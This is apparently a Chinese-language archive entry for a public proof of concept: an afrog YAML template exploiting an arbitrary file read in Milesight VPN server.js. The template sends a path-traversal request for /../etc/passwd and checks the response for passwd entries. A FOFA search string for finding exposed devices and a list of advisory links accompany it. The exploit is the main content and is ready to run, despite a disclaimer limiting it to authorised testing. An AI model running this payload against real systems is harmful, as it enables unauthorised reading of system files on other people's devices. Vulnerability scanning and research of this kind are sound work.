---
title: 'milesight-vpn-serverjs-fileread: Milesight VPN server.js 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Milesight VPN server.js
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/milesight-vpn-serverjs-fileread.yaml
biupoc_url: https://poc.biu.life/ti/SJeG0pesaHWjr7HiugVDytUYxKSzng7ytyat2Z-vW0xsUw7A1Tg_JOyXrP0Lz-h3wY-uNVAEWWil0kWznf_KBQr16wLIvX7bEYCnzf4ZoUeg47gZ2jALNKS_7SeG3BZx
references:
- https://zhuanlan.zhihu.com/p/674876627
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Milesight-VPN-server.js-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2585550.html
- https://www.ddpoc.com/DVB-2023-4698.html
- https://nvd.nist.gov/vuln/detail/CVE-2023-23907
- https://talosintelligence.com/vulnerability_reports/TALOS-2023-1702
- https://github.com/jcad123/MilesightVPN-POC
- https://access.redhat.com/security/cve/cve-2023-23907
- https://www.cybersecurity-help.cz/vdb/SB2023070730
---

# milesight-vpn-serverjs-fileread: Milesight VPN server.js 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SJeG0pesaHWjr7HiugVDytUYxKSzng7ytyat2Z-vW0xsUw7A1Tg_JOyXrP0Lz-h3wY-uNVAEWWil0kWznf_KBQr16wLIvX7bEYCnzf4ZoUeg47gZ2jALNKS_7SeG3BZx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Milesight VPN server.js
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Milesight-VPN"

## PoC

```yaml
id: milesight-vpn-serverjs-fileread

info:
  name: Milesight VPN server.js 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: app="Milesight-VPN"
  tags: milesight,fileread
  created: 2023/09/03

rules:
  r0:
    request:
      method: GET
      path: /../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_milesight-vpn-serverjs-fileread-milesight-vpn-server-js-任意文件读取漏洞.yaml`](../../pocs/2025/2025_milesight-vpn-serverjs-fileread-milesight-vpn-server-js-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/milesight-vpn-serverjs-fileread.yaml
- https://zhuanlan.zhihu.com/p/674876627
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Milesight-VPN-server.js-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2585550.html
- https://www.ddpoc.com/DVB-2023-4698.html
- https://nvd.nist.gov/vuln/detail/CVE-2023-23907
- https://talosintelligence.com/vulnerability_reports/TALOS-2023-1702
- https://github.com/jcad123/MilesightVPN-POC
- https://access.redhat.com/security/cve/cve-2023-23907
- https://www.cybersecurity-help.cz/vdb/SB2023070730
